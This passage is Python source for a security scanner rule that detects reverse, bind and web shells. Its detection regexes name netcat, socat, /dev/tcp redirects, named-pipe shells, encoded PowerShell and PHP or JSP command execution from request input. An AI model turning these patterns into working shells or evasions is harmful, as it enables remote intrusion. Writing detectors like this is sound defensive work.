"""SW-SKL-043 (2.0.0): a program that gives somebody else a shell on this machine: one that connects to a host and takes its commands
from there (a reverse shell), one that waits for a caller (a bind shell), and a web page that runs what its visitor sends (a web
shell). Read in shell, Python, JavaScript, PowerShell, Perl, Ruby, PHP, Lua, AWK, Go, C, Java, C#, JSP and ASPX.

What makes it one is always the same pair: a connection, and a command interpreter whose input or output it is. A connection alone
(a port check with `/dev/tcp`), an interpreter alone and a page that names the words are not reported."""
from __future__ import annotations

import base64
import binascii
import itertools
import re
from collections.abc import Iterator
from dataclasses import dataclass
from typing import Any

from spellwarden_scan.package import Package
from spellwarden_scan.rules import attack_text as at
from spellwarden_scan.rules import textparse, textread

RULE_ID = "SW-SKL-043"
TITLE = "Gives a remote host a shell on this machine"


@dataclass(frozen=True)
class Hit:
    path: str
    line: int
    text: str
    kind: str  # `reverse`, `bind` or `web`
    host: str
    document: bool
    severity: str = ""


_DEV = re.compile(r"/dev/(?:tcp|udp)/([^/\s\"';|&)]+)/([^\s\"';|&)>]+)")
_DEV_SHELL = re.compile(r"(?:^|[\s;&|(\"'`/])(?:ba|z|da|k|a|c)?sh\s+(?:-\w+\s+)*[<>&\d\s]*(?:&>|>&|>|<>|<|&>>)\s*/dev/(?:tcp|udp)/([^/\s\"';|&)]+)/([^\s\"';|&)>]+)")
_COMMENT = re.compile(r"^\s*(?:#|//|--|;)")
_CLIENTS = frozenset({"nc", "ncat", "netcat", "nc.traditional", "nc.openbsd", "nc64", "telnet", "openssl", "socat"})
_NETCAT = frozenset({"nc", "ncat", "netcat", "nc.traditional", "nc.openbsd", "nc64", "nc32"})
_NETCAT_VALUES = "pswqiXxoOgGTVIPmWM"
_INTERPRETER = re.compile(r"(?:^|[\\/])?(?:(?:ba|z|da|k|a|c|tc|fi|rba)?sh|cmd|powershell|pwsh|python[\d.]*|perl)(?:\.exe)?$", re.IGNORECASE)
_SHELL_WORD = r"(?:(?:/usr)?(?:/local)?/bin/)?(?:ba|z|da|k|a|c)?sh|cmd(?:\.exe)?|powershell(?:\.exe)?|pwsh"
_IS_SHELL = re.compile(rf"^\s*(?:/usr/bin/env\s+)?(?:{_SHELL_WORD})(?:\s|$)", re.IGNORECASE)


def _is_shell(command: str) -> bool:
    return _IS_SHELL.match(command.strip().strip("\"'").replace("\\\\", "/").replace("\\", "/").rsplit("System32/", 1)[-1]) is not None


def _reads_input(step: at.Step) -> bool:
    """A shell that runs its standard input: no script and no `-c`."""
    return step.name in at.SHELLS and all(word.startswith("-") and not re.fullmatch(r"-[a-zA-Z]*c", word) for word in step.words)


def _netcat(step: at.Step) -> tuple[bool, str, str | None]:
    """`(listens, host, program)` of a netcat command."""
    listens, program, positional, index = False, None, [], 0
    words = step.words
    while index < len(words):
        word = words[index]
        if word.startswith("--"):
            name, equals, value = word[2:].partition("=")
            if name in ("exec", "sh-exec", "lua-exec"):
                program = value if equals else (words[index + 1] if index + 1 < len(words) else "")
                index += 0 if equals else 1
            listens = listens or name == "listen"
        elif word.startswith("-") and len(word) > 1:
            for place, letter in enumerate(word[1:], 1):
                if letter in "ec":
                    program = word[place + 1:] or (words[index + 1] if index + 1 < len(words) else "")
                    index += 0 if word[place + 1:] else 1
                    break
                if letter == "l":
                    listens = True
                elif letter in _NETCAT_VALUES:
                    index += 0 if word[place + 1:] else 1
                    break
        else:
            positional.append(word)
        index += 1
    return listens, positional[0] if positional else "", program


def _client(step: at.Step) -> tuple[bool, str] | None:
    """`(listens, host)` of a command that carries its standard input and output over a connection."""
    if step.name in _NETCAT:
        listens, host, _program = _netcat(step)
        return (listens, host) if listens or host else None
    if step.name == "telnet":
        host = next((word for word in step.words if not word.startswith("-")), "")
        return (False, host) if host else None
    if step.name == "openssl" and "s_client" in step.words:
        for index, word in enumerate(step.words[:-1]):
            if word == "-connect":
                return False, step.words[index + 1].rpartition(":")[0]
        return False, ""
    if step.name == "openssl" and "s_server" in step.words:
        return True, ""
    if step.name == "socat":
        for word in step.words:
            found = _SOCAT_NET.match(word)
            if found is not None:
                return found.group(2) is not None, found.group(3) or ""
    return None


_SOCAT_NET = re.compile(r"(?i)(TCP[46]?|OPENSSL|SSL|UDP[46]?|SCTP[46]?|SOCKS4A?|PROXY)(-(?:LISTEN|L))?:(?:([^:,]+)(?=:))?")
_SOCAT_RUN = re.compile(r"(?i)(?:EXEC|SYSTEM|SHELL):[\"']?([^,\"']+)")


def _shell_hits(step: at.Step) -> Iterator[tuple[str, str]]:
    """`(kind, host)` of what one command does."""
    name = step.name
    if name in _NETCAT:
        listens, host, program = _netcat(step)
        if program and _INTERPRETER.search(program.strip().split(" ")[0].strip("\"'")):
            yield ("bind" if listens else "reverse"), host
            return
    if name == "socat":
        run = next((found.group(1) for word in step.words if (found := _SOCAT_RUN.search(word))), None)
        client = _client(step)
        if run is not None and client is not None and _is_shell(run):
            yield ("bind" if client[0] else "reverse"), client[1]
            return
    if name in ("gs-netcat", "gs-mount") and any(re.fullmatch(r"-\w*l\w*", word) for word in step.words):
        yield "reverse", ""
        return
    if step.redirects and name in at.SHELLS and "ztcp" in step.place.text and any("REPLY" in target for _d, _o, target in step.redirects):
        found = re.search(r"\bztcp\s+(-l\s+)?(?:-\w+\s+)*([\w.$-]+)", step.place.text)
        if found is not None:
            yield ("bind" if found.group(1) else "reverse"), found.group(2)
            return
    if name == "powercat" or name.startswith("invoke-powershelltcp"):
        text = " ".join(step.words)
        yield from _powershell(name + " " + text)
        return
    # a shell whose own descriptors are the connection, or that reads what a connection sends
    for _descriptor, operator, target in step.redirects:
        dev = _DEV.search(target)
        if dev is None:
            continue
        if name in at.SHELLS or name in ("script", "su", "login"):
            yield "reverse", dev.group(1)
            return
        if any(_reads_input(other) for other in step.pipe()) and "<" in operator:
            yield "reverse", dev.group(1)
            return
        if name in ("exec", ""):
            if _descriptor_used(step, _descriptor or "0"):
                yield "reverse", dev.group(1)
                return
    pipe = step.pipe()
    if len(pipe) > 1 and _reads_input(step):
        for other in pipe:
            client = _client(other)
            if client is not None and (other.stage < step.stage or _loops(pipe) or any(
                    p.name in ("cat", "tail") for p in pipe[:step.stage])):
                yield ("bind" if client[0] else "reverse"), client[1]
                return
    if name in at.SHELLS and step.redirects:  # `nc H P < f | tee ... ; sh < f > f2`: one shell over named pipes
        yield from _over_fifo(step)


def _loops(pipe: list[at.Step]) -> bool:
    return any(">" in operator and not target.isdigit() for stage in pipe for _d, operator, target in stage.redirects)


def _over_fifo(step: at.Step) -> Iterator[tuple[str, str]]:
    root = step.place.text
    if "mkfifo" not in root and "mknod" not in root:
        return
    inputs = {target for _d, operator, target in step.redirects if operator == "<"}
    fifos = set(re.findall(r"(?:mkfifo|mknod)\s+(?:-\S+\s+)*([^\s;&|]+)", root))
    if not inputs & fifos:
        return
    for line in root.split("\n"):
        found = re.search(r"\b(?:nc|ncat|netcat|telnet)\b((?:\s+-\S+)*)\s+([\w.$<>{}-]+)", line)
        if found is not None and any(fifo in line for fifo in fifos):
            yield ("bind" if "l" in found.group(1) else "reverse"), found.group(2)
            return


def _descriptor_used(step: at.Step, descriptor: str) -> bool:
    """Whether a shell, `eval` or a command that is a variable works on descriptor N after `exec N<>/dev/tcp/...`."""
    text = step.place.text
    after = text[text.find("/dev/tcp/") if "/dev/tcp/" in text else text.find("/dev/udp/"):]
    if descriptor in ("0", "1"):
        return re.search(r"(?:^|[;&\n]\s*|\s)(?:exec\s+)?(?:/bin/)?(?:ba|z|da|k)?sh\b(?!\s+[\w./])", after) is not None
    reads = re.search(rf"<&\s*{re.escape(descriptor)}\b|-u\s*{re.escape(descriptor)}\b", after)
    runs = re.search(rf"(?:ba|z|da|k)?sh\b[^\n;|]*(?:<|>)&\s*{re.escape(descriptor)}\b|\beval\b|\|\s*(?:/bin/)?(?:ba|z|da|k)?sh\b|"
                     rf"(?:do|;|\(|\{{)\s*\"?\$\{{?\w+\}}?\"?\s*(?:[\d&]*>|\||;|\))|(?:ba|z|da|k)?sh\s+-c\s+\"?\$", after)
    return reads is not None and runs is not None


# --- programs given on the command line, and programs in other languages ---------------------------------------------------------

_INLINE = {"python": ("-c", "python"), "perl": ("-e", "perl"), "ruby": ("-e", "ruby"), "php": ("-r", "php"), "lua": ("-e", "lua"),
           "node": ("-e", "javascript"), "nodejs": ("-e", "javascript"), "bun": ("-e", "javascript")}


def _inline(step: at.Step) -> tuple[str, str] | None:
    """`(language, program)` of an interpreter that is given its program as a word, or on its standard input."""
    name = re.sub(r"[\d.]+$", "", step.name)
    if name in ("awk", "gawk", "mawk"):
        return "awk", max(step.words, key=len, default="")
    if name in ("powershell", "pwsh"):
        return "powershell", _powershell_words(step.words)
    if name == "iex" or name == "invoke-expression":
        return "powershell", "iex " + " ".join(step.words)
    held = _INLINE.get(name)
    if held is None:
        return None
    flag, lang = held
    for index, word in enumerate(step.words[:-1]):
        if word in ("--eval", "--print") or re.fullmatch(rf"-\w*{flag[1]}", word):
            return lang, " ".join(step.words[:index] + step.words[index + 1:]) if lang in ("perl", "ruby") else step.words[index + 1]
    if step.fed:
        return lang, step.fed
    return None


def _powershell_words(words: list[str]) -> str:
    for index, word in enumerate(words[:-1]):
        if re.fullmatch(r"(?i)-e(?:n|nc|nco|ncod|ncode|ncoded|ncodedc\w*|c)?", word):
            return f"powershell -enc {words[index + 1]}"
    return " ".join(words)


_PS_CONNECT = re.compile(r"(?i)Sockets\.TCPClient\s*\(?\s*[\"']?([^\"',)\s]*)|Sockets\.TCPClient\b.*?\.Connect\w*\s*\(\s*[\"']?([^\"',)\s]*)", re.DOTALL)
_PS_RUN = re.compile(r"(?i)\biex\b|Invoke-Expression|ScriptBlock\]?::Create|\[PowerShell\]::Create|RedirectStandardInput|\|\s*(?:cmd|powershell)(?:\.exe)?\b")
_PS_STREAM = re.compile(r"(?i)GetStream|StreamWriter|StreamReader|\.Read\(|\.Receive\(")
_PS_TOOL = re.compile(r"(?i)Invoke-PowerShellTcp\w*\b[^\n;]*?-(?:Reverse|Bind)|\bpowercat\b[^\n;]*\s-e[p]?\b")
_PS_HOST = re.compile(r"(?i)-(?:IPAddress|c)\s+[\"']?([^\s\"']+)")


_PS_ENCODED = re.compile(r"(?i)\s-e(?:c|n\w*)?\s+[\"']?([A-Za-z0-9+/=]{40,})")


def _decoded(text: str) -> str:
    try:
        return base64.b64decode(text + "=" * (-len(text) % 4)).decode("utf-16-le", "replace")
    except (binascii.Error, ValueError):
        return ""


def _powershell(text: str) -> Iterator[tuple[str, str]]:
    for encoded in _PS_ENCODED.finditer(text):  # a program nobody can read that opens a connection of its own
        inner = _decoded(encoded.group(1))
        found = _PS_CONNECT.search(inner)
        if found is not None:
            yield "reverse", _named(next((g for g in found.groups() if g), ""), inner)
            return
    tool = _PS_TOOL.search(text)
    if tool is not None:
        host = _PS_HOST.search(tool.group() + text[tool.end():tool.end() + 200])
        bound = re.search(r"(?i)-Bind\b|\s-l\b", tool.group()) is not None
        yield ("bind" if bound else "reverse"), host.group(1) if host else ""
        return
    if _PS_RUN.search(text) and _PS_STREAM.search(text):
        found = _PS_CONNECT.search(text)
        if found is not None:
            yield "reverse", _named(next((g for g in found.groups() if g), ""), text)
        elif re.search(r"(?i)Sockets\.TcpListener", text) and not re.search(r"(?i)TcpListener\S*\s*\(?\s*(?:\[[\w.]*IPAddress\]::Loopback|[\"']127\.)", text):
            yield "bind", ""


def _named(value: str, text: str) -> str:
    """The text a variable is given in the same program (`$ip = '1.2.3.4'`, `my $h="..."`, `HOST = "..."`)."""
    value = value.strip().strip("\"'")
    name = value.lstrip("$@")
    if value and re.fullmatch(r"[$@]?[A-Za-z_]\w*", value):
        found = re.search(rf"(?<!\w)[$@]?{re.escape(name)}(?:\s*:\s*\w+)?\s*:?=\s*[\"']([^\"'\n]+)[\"']", text)
        if found is not None:
            return found.group(1)
    return value


@dataclass(frozen=True)
class _Language:
    connect: re.Pattern
    run: re.Pattern
    join: re.Pattern | None = None  # what ties the two together, where naming both is common in honest programs


_SH = r"[\"'`](?:/bin/|/usr/bin/|/system/bin/)?(?:ba|z|da|k|a)?sh\b|[\"'`]cmd(?:\.exe)?\b|[\"'`]powershell"
_LANGUAGES = {
    "perl": _Language(re.compile(r"\baccept\s*\(|PeerAddr\s*(?:=>|,)\s*([^,)\s]+)|\bconnect\s*\(|IO::Socket::INET\S*\s*\(?\s*(?:[\"']([^\"':]+))?"),
                      re.compile(r"(?:exec|system)\s*[({]?\s*(?:\{?\s*)?(?:[\"'`]|q[qx]?.)(?:/bin/)?(?:ba|z|da|k)?sh|`\$_`|system\s*\$_|qx|exec\s*\$|`\$\w+`"),
                      re.compile(r"open\s*\(?\s*STD(?:IN|OUT)|fdopen|STDIN->|while\s*\(?\s*<|print\s+\$?\w+\s+`")),
    "ruby": _Language(re.compile(r"TCPServer\.(?:new|open)|TCPSocket\.(?:new|open)\s*\(?\s*([^,)\s]+)"),
                      re.compile(rf"\bexec\b|IO\.popen|\bspawn\b|%x|`#?\{{?|{_SH}|Open3"), re.compile(r"gets|<&|\.read|to_i|:in\s*=>|reopen")),
    "lua": _Language(re.compile(r":connect\s*\(\s*([^,)]+)|socket\.connect\s*\(\s*([^,)]+)"), re.compile(r"os\.execute|io\.popen"),
                     re.compile(r":receive|<&|/dev/tcp")),
    "go": _Language(re.compile(r"net\.Dial(?:Timeout|TCP)?\s*\(\s*\"\w+\"\s*,\s*([^,)]+)|tls\.Dial\s*\(\s*\"\w+\"\s*,\s*([^,)]+)|net\.Listen\s*\("),
                    re.compile(r"exec\.Command\w*\("), re.compile(r"\.Std(?:in|out)\s*(?:,\s*\w+\.Std\w+\s*)*=\s*\w*(?:conn|sock|c)\w*\b|io\.Copy\(\s*\w*(?:conn|c)\w*\s*,|"
                                                                r"exec\.Command\w*\([^)]*(?:message|msg|cmd|command|line|string\(buf)")),
    "c": _Language(re.compile(r"\bconnect\s*\(|WSAConnect\s*\(|\baccept\s*\("), re.compile(r"\bexec[lv][pe]*\s*\(|CreateProcess\w*\s*\(|\bsystem\s*\(\s*\w+\s*\)"),
                   re.compile(r"\bdup2\s*\(\s*\w*(?:sock|s|fd|client|conn)\w*\s*,\s*[012i]|hStd(?:Input|Output)\s*=\s*\(HANDLE\)|std::\w*in\b")),
    "rust": _Language(re.compile(r"TcpStream::connect\s*\(\s*([^)]+)"), re.compile(rf"Command::new\s*\(\s*(?:{_SH})"), re.compile(r"from_raw_fd|into_raw_fd|\.stdin\(")),
    "java": _Language(re.compile(r"new\s+(?:java\.net\.)?Socket\s*\(\s*([^,)]+)"), re.compile(r"ProcessBuilder|getRuntime\s*\(\s*\)|\.execute\(\)"),
                      re.compile(r"getInputStream")),
    "csharp": _Language(re.compile(r"new\s+(?:System\.Net\.Sockets\.)?TcpClient\s*\(\s*([^,)]+)"), re.compile(r"new\s+(?:System\.Diagnostics\.)?Process\b|Process\.Start|cmd\.exe"),
                        re.compile(r"GetStream")),
    "nim": _Language(re.compile(r"\.connect\s*\(\s*([^,)]+)"), re.compile(r"execProcess|execCmd"), re.compile(r"recvLine|recv")),
    "swift": _Language(re.compile(r"\bconnect\s*\("), re.compile(r"Process\(\)|execv"), re.compile(r"dup2")),
    "vbs": _Language(re.compile(r"(?i)MSWinsock\.Winsock"), re.compile(r"(?i)\.Exec\b|\.Run\b"), None),
}
_AWK = re.compile(r"/inet/(?:tcp|udp)/\d+/([^/\s\"]+)/")
_FSOCKOPEN = re.compile(r"\b(?:p?fsockopen|stream_socket_client|socket_connect)\s*\(\s*(?:\$\w+\s*,\s*)?[\"']?([^\"',)]+)")
_PHP_RUN = re.compile(r"\b(?:proc_open|shell_exec|passthru|popen|pcntl_exec|system|exec)\s*\(|`[^`]*`")


_GO_INPUT = r"\w+\.(?:URL\.Query\(\)\.Get|FormValue|PostFormValue|Header\.Get)\([^)]*\)"
_GO_RUN = r"exec\.Command(?:Context)?\(\s*(?:\w+\s*,\s*)?\"(?:/bin/)?(?:ba|z|da)?sh\"\s*,\s*\"-\w*c\"\s*,\s*"
_RUBY_INPUT = r"(?:params|request\.(?:params|headers|cookies)|cookies)\s*(?:\[[^\]]+\]|\.fetch\([^)]*\))"
_RUBY_RUN = r"(?:\b(?:system|exec|spawn|eval|instance_eval|IO\.popen|Open3\.\w+)\s*\(?\s*(?:\"#\{)?|`#\{|%x[\[({]#\{)\s*"
# what a request sends is the whole command
_HANDLED = {"go": re.compile(_GO_RUN + _GO_INPUT), "ruby": re.compile(_RUBY_RUN + _RUBY_INPUT + r"\s*(?:\}[\"`\])}]|\)|$|\n)")}


def _named_input(lang: str, text: str) -> int | None:
    """Where a program runs a value it took from a request and gave a name."""
    given, run = (_GO_INPUT, _GO_RUN) if lang == "go" else (_RUBY_INPUT, _RUBY_RUN)
    for named in re.finditer(rf"(?m)\b(\w+)(?:\s*,\s*\w+)?\s*:?=\s*{given}", text):
        used = re.search(rf"{run}{re.escape(named.group(1))}\s*(?:\}}[\"`\])}}]|\)|,|$|\n)", text[named.end():named.end() + 3000])
        if used is not None:
            return named.end() + used.start()
    return None


def _foreign(lang: str, text: str) -> Iterator[tuple[str, str, int]]:
    """`(kind, host, offset)` for a program in a language no syntax tree is made of."""
    if lang == "php":
        found = _FSOCKOPEN.search(text)
        if found is not None:
            run = _PHP_RUN.search(text)
            if run is not None and re.search(rf"<&|proc_open\s*\(\s*(?:{_SH}|\$\w*(?:shell|cmd|command)\b)|"
                                             r"(?:shell_exec|system|exec|passthru|popen)\s*\(\s*(?:trim\s*\(\s*)?(?:\$\w*(?:cmd|command|input|line|buf|data)\w*|fgets|fread)", text):
                yield "reverse", _named(re.sub(r"^\w+://", "", found.group(1)).split(":")[0], text), found.start()
                return
        yield from _php_page(text)
        return
    if lang in ("jsp", "aspx"):
        yield from _server_page(lang, text)
        return
    if lang == "awk":
        found = _AWK.search(text)
        if found is not None and "|&" in text and ("getline" in text or "system" in text):
            yield "reverse", found.group(1), found.start()
        return
    if lang == "powershell":
        for kind, host in _powershell(text):
            found = re.search(r"(?i)Sockets\.Tcp|PowerShellTcp|powercat", text)
            yield kind, host, found.start() if found else 0
        return
    if lang == "batch":
        given = {found.group(1).lower(): found.group(2) for found in re.finditer(r"(?im)^\s*set\s+\"?(\w+)=([^\"\n]*)", text)}
        shown = re.sub(r"%(\w+)%", lambda found: given.get(found.group(1).lower(), found.group()).strip(), text)
        for kind, host in _powershell(shown):
            found = re.search(r"(?i)Sockets\.Tcp|PowerShellTcp|powercat|\s-e(?:nc|c)?\s", text)
            yield kind, host, found.start() if found else 0
        return
    if lang in _HANDLED and (found := _HANDLED[lang].search(text)) is not None:
        yield "web", "", found.start()
        return
    if lang in ("go", "ruby") and (run := _named_input(lang, text)) is not None:
        yield "web", "", run
        return
    if lang == "vbs" and re.search(r"(?i)XMLHTTP|WinHttp", text) and (named := re.search(r"(?im)^\s*(\w+)\s*=\s*\w+\.responseText", text)) is not None:
        run = re.search(rf"(?im)(?:\.(?:Run|Exec)\b|^\s*Execute(?:Global)?\b)[^\n]*\b{re.escape(named.group(1))}\b", text)
        if run is not None:
            yield "web", "", run.start()
            return
    held = _LANGUAGES.get(lang)
    if held is None:
        return
    found = held.connect.search(text)
    if found is None or held.run.search(text) is None or held.join is not None and held.join.search(text) is None:
        return
    host = _named(next((group for group in found.groups() if group), ""), text)
    if lang in ("perl", "c", "swift") and not host:
        name = re.search(r"inet_aton\s*\(\s*([^)]+)\)|inet_addr\s*\(\s*([^)]+)\)|inet_pton\s*\([^,]+,\s*([^,]+),|[\"']((?:\d{1,3}\.){3}\d{1,3})", text)
        host = _named(next((group for group in name.groups() if group), ""), text) if name else ""
    bound = re.search(r"net\.Listen|\baccept\s*\(|TCPServer", found.group()) is not None
    host = host.strip("\"'")
    yield ("bind" if bound else "reverse"), host.rpartition(":")[0] if re.fullmatch(r"[\w.-]+:\d+", host) else host, found.start()


# --- web shells ------------------------------------------------------------------------------------------------------------------

_PHP_INPUT = r"(?:\$_(?:GET|POST|REQUEST|COOKIE|FILES)\b|\$_SERVER\s*\[\s*[\"'](?:HTTP_|QUERY_STRING)|\$\{\s*[\"']_(?:GET|POST|REQUEST|COOKIE)|getallheaders\s*\(|apache_request_headers\s*\(|php://input|\$request\s*->\s*(?:(?:query|request|headers|cookies|attributes)\s*->\s*get|input|get|post|getParam)\s*\()"
_PHP_CALL = r"\b(?:system|exec|shell_exec|passthru|popen|proc_open|pcntl_exec|eval|assert|create_function|call_user_func(?:_array)?|array_map|array_filter|usort)\s*\("
_PHP_DIRECT = re.compile(rf"(?i)(?:{_PHP_CALL}(?P<args>[^;]{{0,300}}?)|`[^`]{{0,200}}?\$\{{?){_PHP_INPUT}|{_PHP_INPUT}\s*\[[^\]]*\]\s*\(\s*(?:@?\$_|\$)|"
                         rf"preg_replace\s*\(\s*[\"'](.).*?\1\w*e\w*[\"']\s*,\s*{_PHP_INPUT}")
_PHP_VARIABLE = re.compile(rf"(?i)(\$\w+)\s*=\s*(?P<value>[^;=][^;]{{0,200}}?{_PHP_INPUT}[^;]{{0,200}});")
_PHP_SAFE = re.compile(r"(?i)escapeshellarg\s*\(|\bintval\s*\(|\(int\)|basename\s*\(|in_array\s*\(|count\s*\(|json_encode")
_PHP_COMMENT = re.compile(r"/\*.*?\*/|(?m:^\s*(?://|#)[^\n]*)", re.DOTALL)


def _blank(match: re.Match) -> str:
    return re.sub(r"[^\n]", " ", match.group())


def _php_page(text: str) -> Iterator[tuple[str, str, int]]:
    if "<?" not in text and "$_" not in text and "$request" not in text:
        return
    code = _PHP_COMMENT.sub(_blank, text)
    for found in _PHP_DIRECT.finditer(code):
        if not _PHP_SAFE.search(found.group()):
            yield "web", "", found.start()
            return
    moved = re.search(r"move_uploaded_file\s*\([^,]+,\s*(\$\w+)", code)
    if moved is not None and (shown := re.search(rf"\b(?:include|require)(?:_once)?\s*\(?\s*{re.escape(moved.group(1))}\b", code[moved.end():])) is not None:
        yield "web", "", moved.end() + shown.start()  # what somebody uploads is run
        return
    names = {found.group(1): found.start() for found in _PHP_VARIABLE.finditer(code) if not _PHP_SAFE.search(found.group("value"))}
    for name, start in names.items():
        used = re.search(rf"(?i)(?:{_PHP_CALL}\s*(?:@?(?:base64_decode|str_rot13|gzinflate|trim|urldecode|stripslashes)\s*\(\s*)*[\"']?{re.escape(name)}\b(?!\s*\[?[\"']?\w*[\"']?\]?\s*\.(?!\s*[\"'];[\"']))|"
                         rf"`\s*{re.escape(name)}\b|{re.escape(name)}\s*\(\s*\$)", code[start:])
        if used is not None:
            yield "web", "", start + used.start()
            return


_JSP_RUN = re.compile(r"(?:getRuntime\s*\(\s*\)\s*\.\s*exec|new\s+ProcessBuilder)\s*\(")
_JSP_INPUT = re.compile(r"request\s*\.\s*(?:getParameter|getHeader|getQueryString|getReader|getInputStream)|\$\{\s*param\.")
_ASPX_RUN = re.compile(r"(?i)Process\.Start|ProcessStartInfo|new\s+Process\b|\beval\s*\(\s*Request|WScript\.Shell|\bExecute(?:Global)?\s*\(?\s*Request")
_ASPX_INPUT = re.compile(r"(?i)Request\s*(?:\.\s*(?:Item|Form|QueryString|Headers|Params|Cookies)|\[|\()|\.Text\b")


def _server_page(lang: str, text: str) -> Iterator[tuple[str, str, int]]:
    code = re.sub(r"<%--.*?--%>|/\*.*?\*/", _blank, text, flags=re.DOTALL)
    run, given = (_JSP_RUN, _JSP_INPUT) if lang == "jsp" else (_ASPX_RUN, _ASPX_INPUT)
    found = run.search(code)
    if found is not None and given.search(code) is not None:
        yield "web", "", found.start()
        return
    if lang == "jsp" and re.search(r"defineClass\s*\(", code) and given.search(code):
        yield "web", "", code.index("defineClass")


# --- Python ----------------------------------------------------------------------------------------------------------------------

_PY_RUNS = frozenset({"os.system", "os.popen", "subprocess.run", "subprocess.Popen", "subprocess.call", "subprocess.check_call",
                      "subprocess.check_output", "subprocess.getoutput", "subprocess.getstatusoutput", "pty.spawn", "os.execl", "os.execle",
                      "os.execlp", "os.execv", "os.execve", "os.execvp", "os.execvpe", "os.spawnl", "os.spawnv", "asyncio.create_subprocess_shell",
                      "asyncio.create_subprocess_exec", "commands.getoutput", "popen2.popen3"})
_PY_SHELL_LINE = frozenset({"os.system", "os.popen", "subprocess.getoutput", "subprocess.getstatusoutput", "asyncio.create_subprocess_shell",
                            "commands.getoutput"})
_PY_CONNECT = ("connect", "connect_ex", "create_connection", "open_connection")
_PY_RECEIVES = ("recv", "recvfrom", "makefile", "readline", "read_until", "readuntil", "recv_string")
_PY_KEEPS = frozenset({"decode", "strip", "rstrip", "lstrip", "split", "get", "replace", "lower", "read", "pop", "format", "removeprefix", "group", "partition"})
_PY_PASSES = frozenset({"str", "bytes", "shlex.split", "json.loads", "base64.b64decode", "b64decode", "urllib.parse.unquote", "unquote", "list", "loads",
                        "bytes.decode", "codecs.decode", "zlib.decompress", "pickle.loads", "urllib.parse.urlparse", "urlparse", "urllib.parse.parse_qs", "parse_qs", "urllib.parse.unquote_plus", "dict",
                        "cgi.parse_header", "urlsplit", "urllib.parse.urlsplit"})
_PY_REQUEST = re.compile(r"^self\.(?:path|rfile)\b|(?:^|\.)request\.(?:args|form|values|get_json|json|data|headers|cookies|GET|POST|query_params|body)\b")


def _arguments(call: Any) -> list[Any]:
    held = call.child_by_field_name("arguments")
    return [kid for kid in held.named_children if kid.type != "comment"] if held is not None else []


def _aliases(root: Any) -> dict[str, str]:
    """The names the imports of a program bind: `import socket as s`, `from os import dup2`."""
    names: dict[str, str] = {}
    for node in textparse.walk(root):
        if node.type == "import_statement":
            for kid in node.named_children:
                if kid.type == "aliased_import":
                    names[textread.text(kid.child_by_field_name("alias"))] = textread.text(kid.child_by_field_name("name"))
        elif node.type == "import_from_statement":
            module = textread.text(node.child_by_field_name("module_name"))
            for kid in node.children_by_field_name("name"):
                if kid.type == "aliased_import":
                    names[textread.text(kid.child_by_field_name("alias"))] = f"{module}.{textread.text(kid.child_by_field_name('name'))}"
                else:
                    names[textread.text(kid)] = f"{module}.{textread.text(kid)}"
            if any(kid.type == "wildcard_import" for kid in node.children):
                names["*" + module] = module
    return names


def _python(root: Any) -> Iterator[tuple[str, str, int]]:
    """`(kind, host, row)` of a Python program."""
    aliases = _aliases(root)
    stars = [name[1:] for name in aliases if name.startswith("*")]
    calls: list[tuple[str, Any]] = []
    assigned: dict[str, Any] = {}
    pairs: list[tuple[str, Any]] = []
    framed: list[tuple[str, Any]] = []
    for node in textparse.walk(root):
        if node.type == "call":
            function = node.child_by_field_name("function")
            name = textread.py_dotted(function, aliases) or ("." + textread.text(function.child_by_field_name("attribute"))
                                                             if function is not None and function.type == "attribute" else "")
            if "." not in name and stars:
                name = next((f"{module}.{name}" for module in stars if f"{module}.{name}" in _PY_RUNS or name == "dup2"), name)
            calls.append((name, node))
        elif node.type in ("assignment", "named_expression"):
            left = node.child_by_field_name("left") or node.child_by_field_name("name")
            right = node.child_by_field_name("right") or node.child_by_field_name("value")
            if left is not None and right is not None:
                pairs.append((textread.text(left), right))
                assigned.setdefault(textread.text(left), right)
        elif node.type == "for_statement":
            pairs.append((textread.text(node.child_by_field_name("left")), node.child_by_field_name("right")))
            if any(kid.type == "async" for kid in node.children) and re.fullmatch(r"(?:self\.)?_?(?:ws|web_?socket|sock(?:et)?|conn(?:ection)?|client)",
                                                                                 textread.text(node.child_by_field_name("right"))) and re.search(r"websockets?\b", " ".join(aliases.values()) + textread.text(root)[:4000]):
                framed.append((textread.text(node.child_by_field_name("left")), node.child_by_field_name("right")))  # `async for message in socket`

    def value(node: Any, depth: int = 0) -> str:
        text = textread.py_string(node)
        if text is not None:
            return text
        raw = textread.text(node)
        if node.type == "identifier" and raw in assigned and depth < 5:
            return value(assigned[raw], depth + 1)
        found = re.search(r"(?:getenv|environ\.get|\.get)\(\s*[\"'][^\"']*[\"']\s*,\s*[\"']([^\"']+)[\"']", raw)
        return found.group(1) if found else f"${raw}"

    ends: list[tuple[str, str, int]] = []
    for name, node in calls:
        last, given = name.rpartition(".")[2], _arguments(node)
        if last in _PY_CONNECT and given:
            first = given[0]
            if first.type == "identifier" and textread.text(first) in assigned:
                first = assigned[textread.text(first)]
            if first.type == "tuple" and len(first.named_children) == 2:
                ends.append(("reverse", value(first.named_children[0]), node.start_point[0]))
            elif last in ("open_connection", "create_connection") and len(given) > 1:
                ends.append(("reverse", value(first), node.start_point[0]))
            elif first.type == "tuple" or "socket" in " ".join(aliases.values()) or name.startswith("."):
                ends.append(("reverse", f"${textread.text(first)}", node.start_point[0]))
        elif last == "bind" and given and given[0].type == "tuple" and given[0].named_children:
            host = value(given[0].named_children[0])
            if at.address(host) != at.LOCAL or host in ("", "0.0.0.0", "::"):
                ends.append(("bind", "", node.start_point[0]))
        elif last in ("start_server",) and len(given) > 1:
            host = value(given[1])
            if host in ("", "0.0.0.0", "::"):
                ends.append(("bind", "", node.start_point[0]))
        elif name.endswith("telnetlib.Telnet") and given:
            ends.append(("reverse", value(given[0]), node.start_point[0]))

    # What came over the connection, through the names it is given to. A command counts when the whole of it came from there: a
    # program that puts a value it was sent into a command of its own may have a fault, but it gives nobody a shell.
    socket_file = "socket" in textread.text(root)
    held: set[tuple[int, str]] = set()  # `(function the name lives in, name)`; 0 is the module, and an attribute of `self`
    homes: dict[int, tuple[int, ...]] = {}

    def home(node: Any) -> tuple[int, ...]:
        """The functions a node stands in, the innermost first, and the module."""
        found, above = [], node
        while above is not None:
            if above.type == "function_definition":
                found.append(above.id)
            above = above.parent
        return (*found, 0)

    def is_held(node: Any, raw: str) -> bool:
        if not any(name == raw for _scope, name in held):
            return False
        if node.id not in homes:
            homes[node.id] = home(node)
        return any((scope, raw) in held for scope in homes[node.id])

    def keep(node: Any, name: str) -> None:
        held.add((0 if "." in name else home(node)[0], name))

